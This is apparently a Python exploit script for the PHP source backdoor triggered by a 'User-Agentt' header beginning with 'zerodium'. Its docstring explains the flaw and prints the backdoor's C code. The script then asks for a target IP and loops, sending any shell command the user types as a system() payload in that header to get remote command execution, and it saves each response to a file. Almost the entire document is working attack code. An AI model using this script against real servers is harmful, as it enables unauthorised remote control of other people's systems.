
"""
the backdoor allowed the attacker to execute malicious PHP code directly in the php engine.
on each request it inspected the user-agentt header and if the value started with "zerodium"
it passed the rest of the string to zend__eval_string() which is executed as PHP inside
the zend engine.

malicious code block:
	zval zoh;
	php_output_handler *h;
	zval *enc;

	if ((Z_TYPE(PG(http_globals)[TRACK_VARS_SERVER]) == IS_ARRAY || zend_is_auto_global_str(ZEND_STRL("_SERVER"))) &&
		(enc = zend_hash_str_find(Z_ARRVAL(PG(http_globals)[TRACK_VARS_SERVER]), "HTTP_USER_AGENTT", sizeof("HTTP_USER_AGENTT") - 1))) {
		convert_to_string(enc);
		if (strstr(Z_STRVAL_P(enc), "zerodium")) {
			zend_try {
				zend_eval_string(Z_STRVAL_P(enc)+8, NULL, "REMOVETHIS: sold to zerodium, mid 2017");
			} zend_end_try();
		}
	}
"""


import requests

target_ip = input("target ip: ")
while 1:
    command = input("shell command:")
    payload_headers = {"user-agentt":"zerodiumsystem('"+command+"');"}
    try:
        response = requests.get("http://"+target_ip, headers = payload_headers)
    except requests.exceptions.RequestException:
        print("something went wrong. try again ")
    with open("output.txt", "w") as file:
        file.write(str(response.text))
    
